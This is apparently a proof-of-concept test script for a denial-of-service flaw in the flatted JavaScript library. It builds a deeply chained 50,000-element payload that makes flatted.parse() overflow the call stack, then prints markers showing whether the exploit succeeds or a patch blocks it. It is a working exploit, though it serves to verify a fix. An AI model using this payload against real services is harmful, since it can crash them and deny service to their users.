// PoC for CVE-2026-32141 (CWE-674): flatted.parse() revive phase recurses once
// per linked index with no bound, so a deeply-chained payload overflows the
// call stack and crashes the process (DoS). Advisory repro verbatim. On the
// unpatched (recursive) base this throws "RangeError: Maximum call stack size
// exceeded"; the fix (iterative revive) parses it without overflowing.
const flatted = require('flatted');

// Craft a valid flatted string: a JSON array whose element i is an OBJECT
// {"a":"<i+1>"} whose "a" is a string index referencing the next element, so
// revive() chains one recursive call per link. (The advisory's literal snippet
// used an array of *strings*, which flatted treats as leaf values and does not
// chain; the real format requires objects, as flatted.stringify emits.)
const depth = 50000; // well past V8's default recursion limit
const parts = [];
for (let i = 0; i < depth; i++) parts.push(`{"a":"${i + 1}"}`);
parts.push('{"a":"leaf"}');
const payload = '[' + parts.join(',') + ']';

try {
  flatted.parse(payload);
  console.log('parse completed without overflow');
  console.log('POC_BLOCKED');
} catch (e) {
  console.log('caught:', e && e.name, e && e.message);
  if (e instanceof RangeError || /call stack/i.test(String(e && e.message))) {
    // Unbounded recursion overflowed the stack -> DoS fires.
    console.log('POC_EXPLOIT_SUCCEEDED');
  } else {
    console.log('POC_BLOCKED');
  }
}
